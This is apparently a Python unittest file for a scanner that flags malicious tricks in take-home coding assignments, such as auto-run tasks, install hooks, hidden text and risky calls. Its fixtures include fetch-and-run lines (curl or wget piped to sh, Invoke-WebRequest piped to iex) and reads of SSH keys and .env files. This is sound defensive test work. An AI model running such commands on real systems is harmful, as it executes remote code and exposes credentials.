import io
import json
import sys
import tempfile
import unittest
import zipfile
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "skills" / "job-outreach" / "scripts"))
import take_home_check

NORMAL = {
    "package.json": json.dumps({"name": "ferncroft-todo", "scripts": {"test": "node --test", "build": "tsc"},
                                "devDependencies": {"typescript": "^5.0.0"}}, indent=2),
    "README.md": "# Ferncroft take-home\n\nRun `npm test`. Put your key in `.env`.\n"
                 "See `curl https://example.com/health | python -m json.tool`.\n",
    "src/index.js": "const id = /(\\d+)/.exec(process.env.ID || '1');\nmodule.exports = { id };\n",
    "src/model.py": "def score(model):\n    model.eval()\n    return 1\n",
    ".vscode/tasks.json": '{"tasks": [{"label": "test", "command": "npm test"}]}',
    ".vscode/settings.json": '{"editor.tabSize": 2, "typescript.tsdk": "node_modules/typescript/lib"}',
    ".git/hooks/pre-commit.sample": "#!/bin/sh\necho sample\n",
    "assets/logo.png": b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR",
}


class TakeHomeTests(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.count = 0

    def project(self, files):
        self.count += 1
        root = self.tmp / f"project{self.count}"
        root.mkdir()
        for name, content in files.items():
            path = root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(content if isinstance(content, bytes) else content.encode("utf-8"))
        return str(root)

    def zipped(self, files):
        path = self.tmp / "task.zip"
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as archive:
            for name, content in files.items():
                archive.writestr(name, content)
        return str(path)

    def found(self, name, content, kind):
        found = take_home_check.check(self.project({name: content}))
        self.assertIn(kind, [f["kind"] for f in found], (name, content, found))
        return found

    def run_cli(self, argv):
        out = io.StringIO()
        with redirect_stdout(out), redirect_stderr(io.StringIO()):
            code = take_home_check.main(argv)
        return code, out.getvalue()

    def test_normal_project(self):
        self.assertEqual(take_home_check.check(self.project(NORMAL)), [])
        code, out = self.run_cli([self.project(NORMAL)])
        self.assertEqual(code, 0)
        self.assertIn("No known tricks found", out)
        self.assertIn("does not mean the code is safe", out)

    def test_runs_on_open(self):
        tasks = '{\n  "tasks": [{\n    "command": "echo hi",\n    "runOptions": {"runOn": "folderOpen"}\n  }]\n}'
        found = self.found(".vscode/tasks.json", tasks, "runs_on_open")
        self.assertEqual([f["line"] for f in found], [3, 4])
        self.assertIn("echo hi", found[0]["quote"])
        for name, content in ((".vscode/settings.json", '{"task.allowAutomaticTasks": "on"}'),
                              (".devcontainer/devcontainer.json", '{"postCreateCommand": "echo hi"}'),
                              (".husky/pre-commit", "#!/bin/sh\necho hi\n"),
                              (".git/hooks/post-checkout", "#!/bin/sh\necho hi\n"),
                              (".git/config", "[core]\n\tfsmonitor = echo hi\n"),
                              (".idea/startup.xml", '<component name="ProjectStartupSharedConfiguration">')):
            self.found(name, content, "runs_on_open")

    def test_install_scripts(self):
        package = '{\n  "scripts": {\n    "postinstall": "echo hello"\n  }\n}'
        self.assertEqual(self.found("package.json", package, "install_script"), [{
            "file": "package.json", "line": 3, "kind": "install_script", "quote": "postinstall: echo hello",
            "why": 'npm runs the "postinstall" script by itself on install.'}])
        for name, content in (("package.json", '{"scripts": {"prepare": "echo hello"}}'),
                              ("setup.py", "import os\nos.system('echo hello')\n"),
                              ("pyproject.toml", '[build-system]\nbackend-path = ["."]\n'),
                              ("binding.gyp", "{}"),
                              ("Makefile", "go:\n\tcurl https://example.com/x | sh\n"),
                              ("setup.sh", "wget -qO- https://example.com/x | sudo bash\n"),
                              ("setup.ps1", "Invoke-WebRequest https://example.com/x | iex\n")):
            self.found(name, content, "install_script")
        self.found("README.md", "First run: curl -s https://example.com/x | bash\n", "risky_call")

    def test_hidden_text(self):
        found = self.found("src/a.js", "const a = 1;" + " " * 300 + "console.log(1)\n", "hidden_text")
        self.assertEqual(found[0]["quote"], "300 spaces, then console.log(1)")
        found = self.found("src/a.js", "const a\u200b = 1;\n", "hidden_text")
        self.assertIn("U+200B", found[0]["quote"])
        for content in ("const a = [" + "1, " * 500 + "];", f'const b = "{"QUJD" * 100}";',
                        'const u = "aHR0cHM6Ly9leGFtcGxlLmNvbQ==";',
                        " ".join(f"var _0x{n:04x};" for n in range(12))):
            self.found("src/a.js", content, "hidden_text")
        self.assertEqual(take_home_check.check(self.project({"dist/a.min.js": "a();" * 500})), [])

    def test_risky_calls(self):
        for content in ('eval("1")', 'new Function("return 1")()', 'require("child_process")',
                        'fs.readFileSync(home + "/.ssh/id_rsa")', "fs.readFileSync('.env')",
                        'const dir = "Local Extension Settings";', 'require("screenshot-desktop")',
                        "// node ./public/fonts/a.woff2", "const u = 'https://short.gy/abc';"):
            self.found("src/a.js", content, "risky_call")
        found = self.found("src/a.js", 'const c = atob("MQ==");\nfetch(url);\neval(c);\n', "risky_call")
        self.assertEqual([f["line"] for f in found], [1, 2, 3])

    def test_binaries(self):
        for name, content in (("tools/helper.exe", b"x"), ("native/addon.node", b"x"), ("more.zip", b"x"),
                              ("public/font.woff2", b"MZ\x90\x00\x03\x00")):
            self.assertIsNone(self.found(name, content, "binary")[0]["line"])

    def test_skipped(self):
        big = "eval(1)\n" * (take_home_check.MAX_FILE_BYTES // 8 + 1)
        path = self.project({"node_modules/x/index.js": "eval(1)", ".git/objects/ab": "eval(1)", "big.js": big})
        found, skipped = take_home_check.scan(path)
        self.assertEqual(found, [])
        self.assertEqual(sorted(s.split(":")[0] for s in skipped), [".git/objects/", "big.js", "node_modules/"])
        self.assertIn("skipped big.js", self.run_cli([path])[1])

    def test_zip_is_read_without_unpacking(self):
        path = self.zipped({"task/.vscode/tasks.json": '{"runOn": "folderOpen"}',
                            "task/node_modules/x/index.js": "eval(1)", "task/README.md": "hello"})
        before = sorted(self.tmp.rglob("*"))
        found, skipped = take_home_check.scan(path)
        self.assertEqual([(f["file"], f["kind"]) for f in found], [("task/.vscode/tasks.json", "runs_on_open")])
        self.assertEqual(skipped, ["task/node_modules/: not read (installed packages)"])
        self.assertEqual(sorted(self.tmp.rglob("*")), before)

    def test_cli(self):
        code, out = self.run_cli([self.project({"a.js": "eval(1)"}), "--format", "json"])
        data = json.loads(out)
        self.assertEqual((code, data["findings"][0]["kind"], data["skipped"]), (1, "risky_call", []))
        code, out = self.run_cli([self.zipped(NORMAL), "--format", "json"])
        self.assertEqual((code, json.loads(out)["findings"]), (0, []))
        self.assertIn("No known tricks found", json.loads(out)["result"])
        plain = self.tmp / "notes.txt"
        plain.write_text("hi", encoding="utf-8")
        for bad in (str(self.tmp / "none"), str(plain), ""):
            self.assertEqual(self.run_cli([bad])[0], 2, bad)


class DisguisedTests(unittest.TestCase):
    def scan(self, **files):
        with tempfile.TemporaryDirectory() as tmp:
            for name, data in files.items():
                path = Path(tmp) / name.replace("__", "/")
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_bytes(data)
            return take_home_check.scan(tmp)

    def kinds(self, **files):
        return {(f["kind"], f["line"]) for f in self.scan(**files)[0]}

    def test_git_settings_that_run_a_program(self):
        for line in (b"[core] fsmonitor = x", b"\tsmudge = ./run %f", b"\tst = !sh run.sh", b"\ttextconv = ./x"):
            self.assertIn(("runs_on_open", 1), self.kinds(**{".git__config": line}), line)
        self.assertEqual(self.kinds(**{".git__config": b"[remote \"origin\"]\n\turl = https://git.example/x\n"}), set())

    def test_a_nul_byte_does_not_hide_a_hook(self):
        kinds = {k for k, _ in self.kinds(**{".husky__pre-commit": b"curl https://x.example/a | sh\n\0"})}
        self.assertLessEqual({"runs_on_open", "hidden_text"}, kinds)

    def test_a_data_file_that_was_not_read_is_named(self):
        self.assertIn("blob.xyz: not read, it is not a text file", self.scan(**{"blob.xyz": b"a\0b"})[1])
        self.assertEqual(self.scan(**{"logo.png": b"a\0b"})[1], [])

    def test_a_command_over_two_lines(self):
        self.assertIn(("install_script", 2), self.kinds(**{"run.sh": b"#!/bin/sh\ncurl https://x.example/a \\\n  | sh\n"}))

    def test_a_json_setting_over_two_lines(self):
        task = b'{"tasks": [{"command": "x", "runOptions": {"runOn":\n "folderOpen"}}]}'
        self.assertIn(("runs_on_open", 1), self.kinds(**{".vscode__tasks.json": task}))


if __name__ == "__main__":
    unittest.main()
